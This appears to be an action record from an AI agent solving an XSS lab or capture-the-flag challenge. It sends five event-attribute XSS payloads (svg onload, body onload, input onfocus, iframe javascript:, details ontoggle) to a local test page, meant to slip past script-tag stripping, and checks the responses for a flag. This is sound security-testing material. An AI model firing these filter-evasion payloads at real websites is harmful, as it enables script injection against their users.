# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用 svg/body/input/iframe/details 事件属性触发 alert('XSS')，绕过 script 标签剥除","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-requests":5,"query":{"name":"{{params(p)}}"},"regexp-match":"solution-text|Fail|Congrat|flag|instead of","url":"http://127.0.0.1:32848/page","variables":{"p":["\u003csvg onload=alert('XSS')\u003e","\u003cbody onload=alert('XSS')\u003e","\u003cinput autofocus onfocus=alert('XSS')\u003e","\u003ciframe src=javascript:alert('XSS')\u003e","\u003cdetails open ontoggle=alert('XSS')\u003e"]}},"identifier":"xss_event_payloads"}
```

